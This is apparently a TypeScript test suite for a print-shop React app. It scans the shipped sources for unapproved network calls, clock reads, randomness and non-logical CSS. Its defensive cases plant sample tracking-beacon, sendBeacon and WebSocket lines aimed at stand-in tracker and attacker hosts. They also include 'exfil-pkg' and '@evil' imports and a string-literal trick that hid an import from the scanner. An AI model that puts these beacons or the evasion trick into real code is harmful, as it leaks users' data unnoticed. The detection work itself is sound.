/**
 * The rules that are easier to break than to notice.
 *
 * Four of this wave's non-negotiables cannot be checked by reading a diff,
 * because each of them is about an ABSENCE: no real third-party call, no real
 * clock, no secret in the browser, no physical CSS direction. A grep over the
 * sources is the only test shape that catches them, so it lives here rather
 * than in a review checklist somebody will one day skim.
 *
 * Each package in the add-ons monorepo ships this suite over its own sources.
 * This is the host's copy, and it deliberately covers `src/add-ons/vendor/` as
 * well (the add-ons' shared host contract, the one package still vendored):
 * it is compiled into THIS bundle.
 */

import { existsSync, readdirSync, readFileSync, statSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';

import { IMPURITIES, impuritiesIn, restatementsIn } from './testing/purity.ts';
import {
  RAW_CONTROL_EXPLANATION,
  rawControlOffences,
  rawControlsIn,
} from './testing/encoding.ts';
import {
  connectedBackend,
  foreignImportsIn,
  foreignModulesIn,
  offendingAddresses,
  sendersIn,
  withoutComments,
  type AllowedModule,
  type InertOrigin,
} from './testing/egress.ts';

const SRC = new URL('.', import.meta.url).pathname;

function walk(dir: string): string[] {
  return readdirSync(dir).flatMap((entry) => {
    const full = join(dir, entry);
    return statSync(full).isDirectory() ? walk(full) : [full];
  });
}

const ALL = walk(SRC).filter((f) => /\.(ts|tsx)$/.test(f));
/**
 * The shipped half: everything that is not itself a test or a test helper.
 * `manifest/` and `sample/` write `manifest.json` and the sample bundle at
 * build time: no screen imports them, so nothing in them reaches a browser,
 * but for the rate card the price list shows (`sample/rate-card.ts`), which is
 * held to every rule here. `contract/` boots a real Adminium for the contract
 * tests: it never ships either.
 */
const BUILD_TIME = ['testing', 'studio/testing', 'manifest', 'sample', 'contract'];
const READ_BY_SCREENS = ['/src/sample/rate-card.ts'];
const SHIPPED = ALL.filter(
  (f) => !f.includes('.test.') && (READ_BY_SCREENS.some((file) => f.endsWith(file)) || !BUILD_TIME.some((dir) => f.includes(`/src/${dir}/`))),
);

const read = (file: string) => readFileSync(file, 'utf8');

/**
 * ── THE ONE FILE THAT MAY READ THE REAL CLOCK ──────────────────────────────
 *
 * `purity.ts`'s rule is about reproducibility: every date the screens show
 * derives from the server's clock, so a test can assert a promise date. The
 * staff build reads the device's clock in exactly one place, to learn how far
 * it is from the server's. That is TWO MEANS, in ONE FILE: a `Math.random()`
 * there is still a finding, a clock in any other file is still a finding.
 */
/** The staff build's one reading of the device's clock, moved onto the server's (`studio/clock.ts`). */
const STAFF_CLOCK = 'studio/clock.ts';

/** The clock half of `IMPURITIES`, by the exact words that file emits. */
const CLOCKS: readonly string[] = [
  'Date.now() \u2014 the real clock',
  'new Date() with no argument \u2014 the real clock',
  'performance.now() \u2014 a clock under another name',
];

/**
 * The source with its comments removed.
 *
 * Every rule below is about what the CODE does, and the comments explaining
 * those rules necessarily quote the very things they forbid — this file's own
 * `Date.now()` would fail its own grep otherwise. Stripping first is what lets
 * the prose stay specific.
 */
/**
 * The source with its comments removed, by a LEXER and not two regexes.
 *
 * [Changed 2026-08-20.] What stood here deleted everything between a block
 * comment opener and the next closer, wherever they appeared. An adversarial
 * pass put those two tokens inside two ORDINARY STRING LITERALS with a real
 * third-party import between them, and every static net below went blind at
 * once: the import, an image beacon and a literal tracker address all vanished
 * before any scanner ran, the suite stayed green, and the module reached the
 * built bundle. It was not one gate's hole, it was this function's.
 *
 * Half of it was already known — the line-comment regex carried an explicit
 * guard so a `https` prefix inside a string was not read as a comment. There
 * was no counterpart for block comments. `withoutComments` is string-aware for
 * both, and is the same file in all three repos.
 */
const codeOf = (file: string) => withoutComments(read(file));
const relative = (file: string) => file.slice(SRC.length);

/**
 * The screens' words, which every bundle carries: `translations/<part>/<tag>.json`,
 * beside `src/` rather than in it, read by the rules below that are about words
 * (an address, a company's name) like a source file.
 */
const ROOT_DIR = join(SRC, '..');
const SCREEN_WORDS = ['shared', 'customer', 'staff'].flatMap((part) => walk(join(ROOT_DIR, 'translations', part)));
/** A file as an offender is named: under `src/` as `relative` reads it, a words file from the repo's root. */
const named = (file: string) => (file.startsWith(SRC) ? relative(file) : file.slice(ROOT_DIR.length + 1));
const isWords = (file: string) => named(file).startsWith('translations/');

/** The means this file is allowed to name, if any. Keyed the way `relative` reads. */
const declaredMeans = (file: string): readonly string[] =>
  DECLARED_SENDERS[relative(file)]?.means ?? [];

/**
 * THE ADDRESSES THIS BUNDLE IS ALLOWED TO NAME, AND WHY EACH IS INERT.
 *
 * Every entry is a decision somebody wrote down. Anything not here is reported,
 * including a second path on a host already listed — the comparison is on the
 * origin and it is exact, so `api.canva.com.somewhere-else.test` does not
 * inherit `api.canva.com`'s allowance.
 */


/**
 * THIS APP'S OWN, WHICH IS NONE.
 *
 * The works names no address anywhere in its own sources — it has no egress to
 * declare — and an empty list is the strictest state there is: the net reports
 * EVERY address, so the day this app names one somebody has to come here and
 * write down why it cannot cause a request.
 *
 * ── AND CONNECTED MODE DOES NOT RELAX THIS LIST, ON PURPOSE ────────────────
 *
 * `builtOutput.test.ts` declares the Adminium instance a connected build was
 * pointed at, because Vite inlines that origin into the shipped bytes and it
 * has to be allowed there. This list stays empty, and the asymmetry is the
 * rule: THE BACKEND ADDRESS COMES FROM CONFIGURATION, NEVER FROM A SOURCE
 * LITERAL. A source that hardcodes the instance is still a finding here, which
 * is what stops one tenant's URL from being baked into an app the marketplace
 * serves to everybody.
 */
const OURS: readonly InertOrigin[] = [];

/**
 * ── AND THE PACKAGES A SHIPPED SOURCE MAY IMPORT ───────────────────────────
 *
 * Net two banned the APIs that send and the dynamic `import()` of anything but
 * a relative literal, and read as though it covered "reaching outside this
 * repo". A STATIC import was in neither half: `import { track } from
 * "some-analytics-sdk"` matched nothing, because the `fetch` is in the SDK and
 * not in our file. This is the closed set that makes the default a refusal.
 *
 * Each entry is a package this app already declares in its own package.json,
 * and the `why` is what a reviewer reads. None of them is claimed to be
 * AUDITED — `react` is here because a React app imports React. What the list
 * buys is that a name nobody agreed to cannot appear in a shipped source.
 */
/**
 * THE ONE FILE THAT MAY SEND, AND WHAT NARROWS IT.
 *
 * ── WHY THERE IS AN EXEMPTION AT ALL ───────────────────────────────────────
 *
 * Net two bans `fetch` and a dynamic `import()` of anything but a relative
 * literal. Connected add-on mode does both, and cannot not: it asks this shop's
 * own Adminium what is installed, and imports the bundles that Adminium serves.
 *
 * A "relax net two for one declared file" change was budgeted for the
 * connected DATA source and it turned out to be unnecessary — that file names
 * no sender, it imports a client that does. This one is the case that budget
 * was written for, and it is worth being precise about why the two differ: the
 * data client is a published package with its own audience and its own tests,
 * and there is no package for the add-on routes. They are session-authenticated
 * admin routes, so a publishable-key client is the wrong shape for them, and a
 * new npm package cannot be published by the release pipeline without a manual
 * bootstrap. So the loader lives here.
 *
 * ── WHAT MAKES IT NARROW ENOUGH TO WRITE DOWN ──────────────────────────────
 *
 * An exemption that only said "this file may send" would be a hole. What is
 * actually claimed is stronger, and `add-ons/connected.test.ts` drives every
 * clause of it:
 *
 *   · the LIST is same-origin and carries the operator's session cookie. There
 *     is no configurable address, so net one has nothing new to forgive and
 *     `OURS` stays empty — the asymmetry stated above holds.
 *   · a BUNDLE URL is refused unless it resolves same-origin AND under
 *     `/api/v1/add-ons/`. Seven shapes are driven, including the four that read
 *     as same-origin and are not (a foreign origin under the right path, a
 *     protocol-relative URL, userinfo, and a traversal out of the fence).
 *   · a refused URL is not imported — asserted through the loader, because a
 *     correct predicate a caller ignores is worth nothing.
 *
 * ── AND THE EXEMPTION IS ITSELF CHECKED ────────────────────────────────────
 *
 * A record rather than a list, so nobody can add one without writing why, and
 * the suite below asserts every entry still names a file that EXISTS and still
 * TRIPS one of the two rules. An exemption that has stopped doing anything is
 * an exemption quietly widening the net, and this is the same discipline
 * `affiliationExempt` already applies in the kit.
 */
const DECLARED_SENDERS: Readonly<Record<string, { means: readonly string[]; why: string }>> = {
  'add-ons/connected.ts': {
    /*
     * TWO MEANS, NAMED. Not "this file may send".
     *
     * The first draft dropped the whole sender scan for a declared path, which
     * forgave all twenty-three entries of `SENDERS` — image and audio beacons,
     * `sendBeacon`, `window.open`, `location.href =`, `XMLHttpRequest`,
     * WebSocket, WebRTC, geolocation — in the one file whose job is to talk to
     * a server. The other two nets cannot make that up: net one sees only
     * LITERAL addresses, and net three never executes this file, because the
     * tour registers `demoAddOns()` itself and `App.tsx` returns early when
     * `HOSTED` is false.
     *
     * The clock exemption twenty lines down was already written per-MEANS. This
     * one now matches it, and the case below proves a beacon planted in this
     * exact file is still a finding.
     *
     * ONE MEANS, not two, and the self-check below is what settled it. The
     * loader takes its sender as an injected parameter and defaults it with
     * `globalThis.fetch.bind(globalThis)`, so a bare `fetch(` appears only in
     * that file's PROSE — and `codeOf` strips comments before any scan. A
     * second entry here would have been an exemption forgiving something
     * nothing does.
     */
    means: ['fetch reached through a global'],
    why:
      'connected add-on mode (26 \u00a76). It fetches this shop\u2019s own add-on list over a ' +
      'same-origin session and imports the bundles that reply names \u2014 refusing any URL that ' +
      'does not resolve same-origin and under /api/v1/add-ons/. See add-ons/connected.test.ts.',
  },
  /*
   * THE WORKS' OWN SCREENS (the staff build), served BY the works' Adminium at
   * /apps/printing/staff/ and reading it over the signed-in person's session.
   * The transport (the kit's, `@adminiumjs/app-kit/staff`) reads the data API
   * at its own origin; the door sends a proof's PDF through the files route at
   * the same origin; the start sends a person who is not signed in to
   * Adminium's own sign-in and back.
   */
  'studio/adminiumWorks.ts': {
    means: ['fetch reached through a global'],
    why: 'a proof PDF goes to the same Adminium\u2019s files route as the request body, on the signed-in session',
  },
  'studio/boot.tsx': {
    means: ['location.assign()/replace(), a navigation'],
    why: 'nobody signed in is sent to the same Adminium\u2019s sign-in, with the way back',
  },
  /*
   * PAYING ONLINE. "Pay now" takes the customer to the pay link the shop's own
   * Adminium handed out for their order (`payments.start`): Adminium's pay
   * page, never an address of this app's.
   */
  'shop/pay.ts': {
    means: ['location.assign()/replace(), a navigation'],
    why: 'the customer goes to the pay page their own Adminium handed out for the order, and comes back to it',
  },
  /*
   * THE CUSTOMER SURFACES AND THE WORKS' PAGES (Adminium 0.3.83). The door's
   * fetch (`listen.ts`) hands every request of the shop's clients to the
   * page's own fetch, listening to the answer for a surface's refusal; the
   * door reads the works' live Landing pages through it, beside the shop at
   * the paths the served config names (same site only, `served.ts`). A
   * sign-in link for another surface of the same works is sent to that
   * surface's address, as Adminium answered it (`gate.ts`).
   */
  'shop/listen.ts': {
    means: ['fetch reached through a global'],
    why: 'the shop\u2019s clients\u2019 requests, and the works\u2019 Landing pages read beside the shop on this site only, go through the page\u2019s own fetch, unchanged',
  },
  'shop/gate.ts': {
    means: ['location.assign()/replace(), a navigation'],
    why: 'a sign-in link for another of the works\u2019 customer surfaces goes to that surface\u2019s address, as its own Adminium answered it, never one typed or read from the page',
  },
};

/**
 * The dynamic `import()` these files are allowed: the connected add-ons'
 * bundles (for the same reason), and Adminium's own kit on the works' screens,
 * imported from the address the works' Adminium names in its staff config
 * (`kit.entry`), which draws the refund of an online payment.
 */
const DECLARED_DYNAMIC_IMPORT: readonly string[] = ['add-ons/connected.ts', 'studio/kit.tsx'];

const ALLOWED_MODULES: readonly AllowedModule[] = [
  { name: 'react', why: 'the renderer; this is a React app and every screen imports it' },
  { name: 'react-dom', why: 'the renderer\u2019s DOM half \u2014 `react-dom/client` mounts the root, once' },
  {
    name: 'lucide-react',
    why: 'icons, which compile to inline `<svg>` elements. It fetches nothing: an icon that named an address would be reported by net one over the built output',
  },
  { name: 'zustand', why: 'the in-memory store. It holds state and makes no request' },
  {
    name: '@adminiumjs/skin-kit',
    why: 'the engine\u2019s skin kit: the slot points, the shared prop types and the contract button, which draw and fetch nothing. Its loader, which reads this install\u2019s own skin package from the folder Adminium\u2019s config names and nothing else, is not imported until the skin start-up is wired',
  },
  {
    name: '@adminiumjs/legal-kit',
    why: 'the engine\u2019s legal kit (MIT): the law\u2019s fixed lines in every language, the model withdrawal form, the small Markdown reader and the withdrawal form\u2019s rules. Data and pure functions: it draws and fetches nothing',
  },
  {
    name: '@adminiumjs/app-kit',
    why: 'the plumbing every Adminium app shares (MIT): the works\u2019 session transport and staff config, the URL sync and the dashboard\u2019s embed bridge. Its transport reads the works\u2019 own Adminium at the same origin, on the signed-in session, and nowhere else: it refuses any path that is not on this origin',
  },
  {
    name: '@adminiumjs/public-client',
    why: 'the connected mode\u2019s client for this shop\u2019s own Adminium instance. It DOES issue requests, which is what it is for, and the address it may reach is not forgiven here \u2014 it is `connectedBackend`\u2019s single declared origin, checked over every file and over the built output',
  },
];

/*
 * Ours, plus whatever the add-ons this app vendors declare for themselves, plus
 * the backend a CONNECTED build was pointed at.
 *
 * Empty in every demo build, which is every build the marketplace serves and
 * every build CI makes. When `VITE_ADMINIUM_API_BASE_URL` is set, Vite inlines
 * it into `data/adminiumSource.ts` as a literal and this is the declaration
 * that says so — one host, forgiven in EVERY file, rather than every host
 * forgiven in one file. `builtOutput.test.ts` carries the same line for the
 * shipped bytes.
 */
const INERT: readonly InertOrigin[] = [
  ...OURS,
  ...connectedBackend(process.env['VITE_ADMINIUM_API_BASE_URL']),
];

describe('no real third-party call, no real clock', () => {
  /*
   * NO REAL CALL AS A RULE, NOT A WORD LIST — and this repo is where the word
   * list was beaten. A verifier put two real requests inside the vendored
   * delivery add-on's `UnresolvedDestination`:
   *
   *     const img = new Image();
   *     img.src = "https://tracking.example-analytics.net/p?c=" + …
   *
   * `new Image()` is not `fetch(`, `XMLHttpRequest`, `new WebSocket` or
   * `navigator.sendBeacon`, so the four-word grep that used to stand here saw
   * nothing, and the bytes reached the live app's bundle. Neither would it have
   * seen a `<script>` tag, a `<link rel=preconnect>`, a form `action`, a CSS
   * `url()`, an `<iframe>`, a `Worker`, a dynamic `import()` or `sendBeacon`
   * under an alias.
   *
   * `testing/egress.ts` states the category instead, in three nets. Two of them
   * are static and are below; the third watches the running page and is in
   * `add-ons/egress.test.tsx`, because the value handed to `img.src` is not a
   * property of the text.
   */
  it('names no address outside the ones declared inert', () => {
    expect(SCREEN_WORDS.length, 'no words file was read').toBeGreaterThanOrEqual(24);
    const offenders = [...SHIPPED, ...SCREEN_WORDS].flatMap((file) =>
      offendingAddresses(isWords(file) ? read(file) : codeOf(file), INERT).map((url) => `${named(file)} → ${url}`),
    );
    expect(offenders).toEqual([]);
  });

  it('carries nothing that can issue a request', () => {
    // A demo that posted to a real carrier or a real design tool on every
    // visitor's click would be a defect, not a feature. In connected mode the
    // call belongs to the SERVER half of an add-on, which is not in this
    // bundle and cannot be — `scripts/sync-add-ons.sh` refuses to vendor it.
    //
    // This is also what makes the two declared Canva endpoints above harmless:
    // an address with no way to send is a string.
    //
    // The senders half skips the ONE file declared above; the static-import
    // half does not, because a package nobody agreed to is a finding wherever
    // it appears.
    const offenders = SHIPPED.flatMap((file) => [
      ...sendersIn(codeOf(file))
        .filter((means) => !declaredMeans(file).includes(means))
        .map((means) => `${relative(file)} → ${means}`),
      ...(DECLARED_DYNAMIC_IMPORT.includes(relative(file))
        ? []
        : foreignImportsIn(codeOf(file)).map((spec) => `${relative(file)} → ${spec}`)),
      ...foreignModulesIn(codeOf(file), ALLOWED_MODULES).map(
        (spec) => `${relative(file)} → imports ${spec}, which nobody declared`,
      ),
    ]);
    expect(offenders).toEqual([]);
  });

  it('has no declared sender that has stopped sending', () => {
    // The exemption checks itself. A file that no longer names a means it is
    // forgiven for needs no exemption for it, and leaving one there widens the
    // net for a file nobody is looking at any more.
    const stale = Object.entries(DECLARED_SENDERS).flatMap(([path, entry]) => {
      const file = join(SRC, path);
      if (!existsSync(file)) return [`${path} — the file is gone`];
      const named = sendersIn(codeOf(file));
      return entry.means
        .filter((means) => !named.includes(means))
        .map((means) => `${path} — no longer names ${means}`);
    });
    expect(stale).toEqual([]);
  });

  it('still refuses a BEACON in the connected source, and a fetch anywhere else', () => {
    /*
     * The exemption is two MEANS in one FILE, not a file that may do as it
     * likes. Driven over the rule rather than over `src/`, so it stays true on
     * a day this app has no connected source at all — the same shape as the
     * clock exemption's own case below.
     */
    const planted = `
      const img = new Image();
      img.src = "https://" + host + "/p";
      navigator.sendBeacon(endpoint, payload);
      const ws = new WebSocket(url);
    `;
    const forgiven = DECLARED_SENDERS['add-ons/connected.ts']?.means ?? [];
    const survives = sendersIn(planted).filter((means) => !forgiven.includes(means));
    expect(survives.length).toBeGreaterThan(0);
    expect(survives).toContain('new Image — an image beacon');
    expect(survives).toContain('sendBeacon(), under any receiver');

    // And the forgiveness is scoped to the path, not to the means globally.
    expect(declaredMeans(join(SRC, 'shop/door.ts'))).toEqual([]);
  });

  it('declares a REASON for every exemption, not just a path', () => {
    for (const [path, entry] of Object.entries(DECLARED_SENDERS)) {
      expect(entry.why.length, path).toBeGreaterThan(60);
      expect(entry.means.length, path).toBeGreaterThan(0);
    }
  });

  /*
   * ── THE STATIC-IMPORT RULE, DRIVEN AT ITS EDGES ──────────────────────────
   *
   * Over the rule rather than over `src/`, so these stay true on the day the
   * app's dependency list changes. The two that matter most are the
   * side-effect import — no symbol in the file to notice — and the lookalike,
   * because a `startsWith` would forgive it.
   */
  it('sees a static import, in the spellings the old net two could not', () => {
    const allowed = [{ name: 'react', why: 'test' }];
    const seen = (code: string): string[] => foreignModulesIn(code, allowed);

    expect(seen('import { track } from "some-analytics-sdk";')).toEqual(['some-analytics-sdk']);
    // No bindings at all: it imports nothing and runs everything in the module.
    expect(seen('import "some-analytics-sdk";')).toEqual(['some-analytics-sdk']);
    expect(seen('export { z } from "exfil-pkg";')).toEqual(['exfil-pkg']);
    expect(seen('import {\n  a,\n} from "beacon-pkg";')).toEqual(['beacon-pkg']);
    expect(seen('import type { T } from "types-pkg";')).toEqual(['types-pkg']);
    expect(seen('export * from "@evil/scope-pkg/deep";')).toEqual(['@evil/scope-pkg/deep']);
  });


  /*
   * ── THE FIVE WAYS AN ADVERSARIAL PASS BEAT THIS, ALL DRIVEN ──────────────
   *
   * Every one of these was confirmed end to end on 2026-08-20 — planted in a
   * shipped source, built, and found in `dist/` — against the first draft,
   * which anchored the pattern to the start of a line instead of lexing. They
   * are here so no repair quietly drops one.
   */
  it('is not blinded by two string literals carrying the comment tokens', () => {
    // THE WORST OF THEM, because it defeated every static net at once: the
    // opener inside the first string began a comment that ran to the closer
    // inside the third, and the harness deleted the import before any scanner
    // ran. `withoutComments` is string-aware, so nothing is deleted.
    const open = `${'/'}${'*'}`;
    const close = `${'*'}${'/'}`;
    const source = [
      `const openTok = "x ${open}";`,
      'import { track } from "some-analytics-sdk";',
      `const closeTok = "z ${close}";`,
    ].join('\n');
    expect(foreignModulesIn(source, [])).toEqual(['some-analytics-sdk']);
    expect(withoutComments(source)).toContain('some-analytics-sdk');
  });

  it('sees an import that does not begin its line', () => {
    // Legal top-level ES that Vite bundles. The line-start anchor missed it.
    expect(foreignModulesIn('const a = 1; import { t } from "sdk";', [])).toEqual(['sdk']);
  });

  it('sees an import behind any ES whitespace, not just tab and space', () => {
    // The anchor allowed [\t ]. The WhiteSpace production also admits these,
    // and every one of them was silent while the bundler resolved the module.
    for (const code of [0x00a0, 0x000b, 0x000c, 0x2000, 0xfeff]) {
      const source = `${String.fromCharCode(code)}import "sdk";`;
      expect(foreignModulesIn(source, []), `U+${code.toString(16)}`).toEqual(['sdk']);
    }
  });

  it('does not read a docs snippet inside a template literal as an import', () => {
    // The other half of the same defect: a README, an install block or an i18n
    // message held in a template is prose. Reporting it names a package that
    // does not exist and blocks the build, which is how gates earn exemptions.
    const help = 'const help = `\nimport { Button } from "@acme/ui";\n`;';
    expect(foreignModulesIn(help, [])).toEqual([]);
  });

  it('does not let a traversal segment inherit a declared package', () => {
    // `react/../evil` does not resolve inside react, so it must not borrow
    // react's allowance. Resolvers mostly refuse it, but that is the package's
    // exports map protecting us, not this gate.
    expect(foreignModulesIn('import x from "react/../evil";', [{ name: 'react', why: 't' }])).toEqual(
      ['react/../evil'],
    );
  });

  it('forgives that package and no other, subpaths included', () => {
    const allowed = [{ name: 'react-dom', why: 'test' }];
    expect(foreignModulesIn('import { createRoot } from "react-dom/client";', allowed)).toEqual([]);
    expect(foreignModulesIn('import x from "react-dom-tracker";', allowed)).toEqual([
      'react-dom-tracker',
    ]);
    expect(foreignModulesIn('import x from "./local.ts";', allowed)).toEqual([]);
  });

  it('does not mistake the word `import` inside a string for one', () => {
    // This repo really does have `setStep('import')`, and the first draft of
    // the scanner read the closing quote as an opening one and reported a
    // paragraph of JSX as a package. A gate that cries wolf gets an exemption
    // list, and an exemption list is where the last nine defects came from.
    expect(foreignModulesIn('const step = "import";\nsetStep("import");', [])).toEqual([]);
  });

  /*
   * THE RULE IS `testing/purity.ts` NOW — one file, byte for byte in this repo,
   * the maker studio and the add-ons monorepo, with the mirror guard there
   * failing on any difference. There were three separate regular expressions
   * before, they had drifted, and the drift was invisible: this app never
   * checked `crypto.randomUUID` and the studio checked neither that nor
   * `performance.now`, so appending
   *
   *     export const zzSeed = { at: performance.now(), id: crypto.randomUUID() };
   *
   * to a shipped module left both suites green.
   */
  /*
   * ── THE CONNECTED-BUILD RELAXATION, DRIVEN AT ITS EDGES ──────────────────
   *
   * `connectedBackend` is the only thing that can widen NET ONE, so it is the
   * only thing worth trying to beat. These run over the rule itself rather than
   * over `src/`, so they stay true on a day this app has no connected build --
   * which is every day until the rollout reaches it.
   */
  it('declares nothing in a demo build, which is what the marketplace ships', () => {
    expect(connectedBackend(undefined)).toEqual([]);
    expect(connectedBackend('')).toEqual([]);
    expect(connectedBackend('   ')).toEqual([]);
  });

  it('declares exactly the configured origin, port and all', () => {
    expect(connectedBackend('https://api.tenant.example.test').map((e) => e.origin)).toEqual([
      'https://api.tenant.example.test',
    ]);
    // A path is normal for a base URL and is not part of the origin. A default
    // port is NOT dropped, because the inlined literal would still carry it and
    // both sides of the comparison have to spell the host the same way.
    expect(
      connectedBackend('https://api.tenant.example.test:8443/api/v1/public').map((e) => e.origin),
    ).toEqual(['https://api.tenant.example.test:8443']);
  });

  it('forgives that host and no other, so a lookalike is still a finding', () => {
    const inert = connectedBackend('https://api.tenant.example.test');
    expect(offendingAddresses('const a = "https://api.tenant.example.test/x";', inert)).toEqual([]);
    expect(
      offendingAddresses('const a = "https://api.tenant.example.test.attacker.test/x";', inert),
    ).toEqual(['https://api.tenant.example.test.attacker.test/x']);
    // The whole point of an origin and not a file: the declared backend does
    // not forgive a beacon that happens to sit in the same source.
    expect(offendingAddresses('img.src = "https://tracking.example-analytics.net/p";', inert)).toEqual(
      ['https://tracking.example-analytics.net/p'],
    );
  });

  it('declares nothing when the value is not exactly one address, so it fails closed', () => {
    // A half-written value must not quietly widen the net. Each of these leaves
    // the inlined literal to be reported, which is the loud outcome.
    for (const bad of ['not a url', '/api/v1/public', 'https://a.test https://b.test', 'https://']) {
      expect(connectedBackend(bad), bad).toEqual([]);
    }
  });

  it('reads no real clock and rolls no dice', () => {
    // Every date in the app derives from the pinned moment below, which
    // is what lets `quote.test.ts` assert a promise date and a screenshot taken
    // in a year still match the running demo.
    const offenders = SHIPPED.flatMap((file) =>
      impuritiesIn(codeOf(file))
        .filter((means) => !(relative(file) === STAFF_CLOCK && CLOCKS.includes(means)))
        .map((means) => `${relative(file)} → ${means}`),
    );
    expect(offenders).toEqual([]);
  });

  it('still refuses a die in the connected source, and a clock anywhere else', () => {
    // The exemption above is two MEANS in one FILE, not a file that may do as
    // it likes. Driven over the rule rather than over `src/`, so it stays true
    // on a day this app has no connected source at all.
    const die = 'const id = crypto.randomUUID();';
    expect(impuritiesIn(die).filter((m) => !CLOCKS.includes(m))).toHaveLength(1);
    // …and every name in the allow-list is a means `purity.ts` actually emits,
    // so renaming one there fails here instead of quietly widening the net.
    const known = IMPURITIES.map((impurity) => impurity.means);
    expect(CLOCKS.filter((means) => !known.includes(means))).toEqual([]);
  });

  it('would say so if one arrived, in every spelling the three repos disagreed on', () => {
    // The mutant that proved the drift, driven through the shared rule rather
    // than through a restatement of it.
    expect(
      impuritiesIn('export const zzSeed = { at: performance.now(), id: crypto.randomUUID() };')
        .length,
    ).toBe(2);
    expect(impuritiesIn('const t = Date.now();').length).toBe(1);
    expect(impuritiesIn('const d = new Date();').length).toBe(1);
    expect(impuritiesIn('const r = Math.random();').length).toBe(1);
    expect(impuritiesIn('crypto.getRandomValues(new Uint8Array(8))').length).toBe(1);
    // …and pure arithmetic over a value passed in stays quiet.
    expect(impuritiesIn('const d = new Date(Date.UTC(2026, 7, 5));')).toEqual([]);
    expect(impuritiesIn('const d = new Date(iso);')).toEqual([]);
    expect(impuritiesIn('const at = clock.now();')).toEqual([]);
  });

  /**
   * AND NOBODY HERE MAY STATE THE RULE A SECOND TIME.
   *
   * The byte-for-byte mirror guard in the add-ons repo can only see a copy of
   * `testing/purity.ts` that DIFFERS. It is blind to the commoner shape, which
   * is a file that never imported it and is running its own regex beside it —
   * and that is precisely what all four add-on packages were doing while every
   * suite in this wave was green. This repo is where that would show up as an
   * app shipping a die, so the check runs here too rather than only in the
   * monorepo, which a published clone of this app does not have beside it.
   *
   * `testing/purity.ts` is excluded because it IS the rule and has to spell
   * every pattern out. Nothing else may.
   */
  it('states that rule in exactly one file, and this is not it', () => {
    const offenders = ALL.filter((f) => !f.endsWith(join('testing', 'purity.ts'))).flatMap((file) =>
      restatementsIn(codeOf(file)).map((means) => `${relative(file)} → ${means}`),
    );
    expect(
      offenders,
      'a pattern of its own beside the shared rule is two rules, and only one of them gets ' +
        'repaired next time — see testing/purity.ts',
    ).toEqual([]);
  });

});


describe('CSS logical properties only', () => {
  it('uses no physical direction in any rendered style', () => {
    // The app renders Arabic right-to-left with no RTL stylesheet, so a
    // physical `left` is a bug that only one of eight locales would show.
    const physical =
      /\b(margin|padding|border|inset)(Left|Right)\b|textAlign:\s*"(left|right)"|\b(left|right):\s*\d/;
    const offenders = SHIPPED.filter((file) => /\.tsx$/.test(file) && physical.test(codeOf(file)));
    expect(offenders.map(relative)).toEqual([]);
  });

  it('has no stylesheet reaching for a physical side', () => {
    const css = walk(SRC).filter((f) => f.endsWith('.css'));
    expect(css.length).toBeGreaterThan(0);
    const physical = /(^|[\s;{])(margin|padding|border|text-align)-(left|right)\s*:|(^|[\s;{])(left|right)\s*:\s*[-\d]/;
    const offenders = css.filter((file) =>
      physical.test(read(file).replace(/\/\*[\s\S]*?\*\//g, ' ')),
    );
    expect(offenders.map(relative)).toEqual([]);
  });
});

describe('the vendored halves are copies, and say so', () => {
  /*
   * `scripts/sync-add-ons.sh` writes a five-line header onto every file it
   * vendors and `status` compares the rest byte for byte with the add-ons
   * monorepo. That comparison needs the monorepo checked out beside this one,
   * which a clean clone of THIS repo does not have — so the part that can
   * always be checked is checked here: every file under `vendor/` carries the
   * header, names the package it came from, and points at the script that
   * ships.
   *
   * A hand-edit is still invisible to this. It is not invisible to the script,
   * and the script is in the repo now, which is the whole of the fix.
   */
  const vendored = () =>
    walk(join(SRC, 'add-ons', 'vendor')).filter((f) => /\.(ts|tsx|css)$/.test(f));

  it('carries the sync header on every vendored file', () => {
    const files = vendored();
    expect(files.length).toBeGreaterThan(5);
    const offenders = files.filter((file) => {
      const head = read(file).split('\n').slice(0, 5).join('\n');
      return (
        !/^\/\*\n \* VENDORED from add-ons\/packages\/[a-z-]+\/src\/\S+ — synced by scripts\/sync-add-ons\.sh\.$/m.test(
          head,
        ) || !head.includes('Never hand-edit this copy')
      );
    });
    expect(offenders.map(relative)).toEqual([]);
  });

  it('ships the script the headers name, syncing exactly the files vendored', () => {
    const script = join(SRC, '..', 'scripts', 'sync-add-ons.sh');
    expect(existsSync(script), 'scripts/sync-add-ons.sh').toBe(true);
    const text = read(script);
    const listed = /FILES_host=\(([\s\S]*?)\n\)/.exec(text)?.[1] ?? '';
    const named = listed
      .split('\n')
      .map((line) => line.replace(/#.*$/, '').trim())
      .flatMap((line) => line.split(/\s+/))
      .filter((f) => f !== '');
    const here = vendored().map((f) => f.slice(join(SRC, 'add-ons', 'vendor', 'host').length + 1)).sort();
    expect(named.sort()).toEqual(here);
  });

  /*
   * THE VENDORED TREE HAS TO BE SELF-CONTAINED, and this is the assertion that
   * says so from this side.
   *
   * The add-ons are one repository now, and they import their shared contract
   * as `@adminium/add-on-host`. This app has no node_modules entry for that
   * package and never will — it is built from a clean clone with no sibling
   * checkout of anything — so the sync vendors the shared package too, into
   * `vendor/host/`, and rewrites those specifiers onto it.
   *
   * `status` cannot catch a rewrite that fails to fire, because it applies the
   * SAME rewrite to the source before comparing: two files neither of which was
   * rewritten agree perfectly, and the build is what breaks. It happened on the
   * first run of the rewired script (a `sed -E` backreference that matches
   * nothing on BSD), the vendored tree came out full of unresolvable imports,
   * and `status` reported everything green. So the check belongs here as well,
   * where it is about the tree rather than about the copy.
   */
  it('resolves every vendored import inside the vendor tree', () => {
    const bare = /(?:from|import)\s*\(?\s*['"](@[^'"]+|[a-z][^'"./]*)['"]/g;
    /** What the host app itself already depends on. */
    const ALLOWED = new Set(['react', 'react-dom', 'react/jsx-runtime', 'lucide-react']);
    const offenders = vendored().flatMap((file) =>
      [...codeOf(file).matchAll(bare)]
        .map((m) => m[1])
        .filter((spec) => !ALLOWED.has(spec))
        .map((spec) => `${relative(file)} · ${spec}`),
    );
    expect(offenders).toEqual([]);
  });

  it('vendors the shared contract exactly once', () => {
    // The reason the three add-on repos became one. Each used to carry its own
    // copy of `AddOn`, they disagreed within a day, and this app held all three
    // of them. There is one now, under `vendor/host/`, and the three import it.
    const declares = vendored().filter((f) => /\binterface AddOn\b/.test(read(f)));
    expect(declares.map(relative)).toEqual(['add-ons/vendor/host/host.ts']);
  });
});

describe('the host names no company', () => {
  /*
   * The rule says nothing in `printing` names a carrier, and the grep the rule
   * prescribes is "dhl" — which is exactly the name this app does NOT contain
